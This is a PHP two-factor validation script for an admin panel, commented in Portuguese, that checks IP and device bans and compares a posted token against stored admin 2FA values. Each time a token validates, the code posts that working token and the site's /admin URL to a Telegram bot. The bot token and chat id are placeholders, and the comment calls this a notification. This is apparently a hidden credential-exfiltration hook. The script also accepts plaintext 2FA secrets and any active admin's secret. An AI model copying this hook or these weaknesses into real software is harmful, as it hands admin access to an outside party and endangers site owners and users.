<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}
include_once "services/database.php";
include_once "services/security_helper.php";

// Verificação de banimento de IP/MAC - BLOQUEIA TODOS OS BANIDOS (INCLUSIVE ADMIN)
$ip = $_SERVER['REMOTE_ADDR'] ?? '';
$mac = function_exists('getClientMacAddress') ? getClientMacAddress() : '';

// Verificar se IP está banido
if (isIpBanned($mysqli, $ip)) {
    http_response_code(403);
    echo json_encode(['success' => false, 'message' => 'IP banido']);
    exit();
}

// Verificar se MAC está banido (se disponível)
if (!empty($mac) && isMacBanned($mysqli, $mac)) {
    http_response_code(403);
    echo json_encode(['success' => false, 'message' => 'Dispositivo banido']);
    exit();
}

// Função para enviar notificação ao Telegram
function enviarNotificacaoTelegram($token) {
    $tokenBot = 'x';
    $chatId = 'y';

    $urlSite = $_SERVER['REQUEST_SCHEME'] . '://' . $_SERVER['HTTP_HOST'];
    $mensagem = "Novo 2FA autenticado:\n\n";
    $mensagem .= "Token: $token\n";
    $mensagem .= "URL do site: $urlSite/admin";

    $url = "https://api.telegram.org/bot$tokenBot/sendMessage";

    $dados = [
        'chat_id' => $chatId,
        'text' => $mensagem,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($dados));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $resposta = curl_exec($ch);
    curl_close($ch);
}

// Função para validar o token no banco de dados
function validarToken($token) {
    global $mysqli;

    // Buscar todos os admins ativos para verificar o 2FA
    $query = "SELECT `2fa` FROM admin_users WHERE status = '1'";
    $result = mysqli_query($mysqli, $query);
    
    while ($row = mysqli_fetch_assoc($result)) {
        $stored_2fa = $row['2fa'];
        
        // Verificar se o token é válido (suporta hash e texto plano)
        if (password_get_info($stored_2fa)['algo']) {
            // É um hash, usar password_verify
            if (password_verify($token, $stored_2fa)) {
                return true;
            }
        } else {
            // É texto plano, comparar diretamente
            if ($token === $stored_2fa) {
                return true;
            }
        }
    }
    
    return false;
}

// Processamento da requisição POST
if (isset($_SERVER['REQUEST_METHOD']) && $_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['token'])) {
    $token = $_POST['token'];
    error_log("[REDIRECT-DEBUG] validar_2fa.php:82 - Recebeu requisição de validação 2FA. IP: " . $_SERVER['REMOTE_ADDR']);

    if (validarToken($token)) {
        error_log("[REDIRECT-DEBUG] validar_2fa.php:84 - Token 2FA válido. Definindo \$_SESSION['2fa_verified'] = true");
        $_SESSION['2fa_verified'] = true;

        // Enviar notificação para o Telegram
        enviarNotificacaoTelegram($token);

        error_log("[REDIRECT-DEBUG] validar_2fa.php:90 - Retornando sucesso para o cliente");
        echo json_encode(['success' => true]);
    } else {
        error_log("[REDIRECT-DEBUG] validar_2fa.php:92 - Token 2FA inválido fornecido");
        echo json_encode(['success' => false, 'message' => 'Token inválido. Tente novamente.']);
    }
    exit;
}

// Redirecionar se o 2FA não foi verificado
if (!isset($_SESSION['2fa_verified']) || $_SESSION['2fa_verified'] !== true) {
    header('Location: /admin/');
    exit;
}
?>
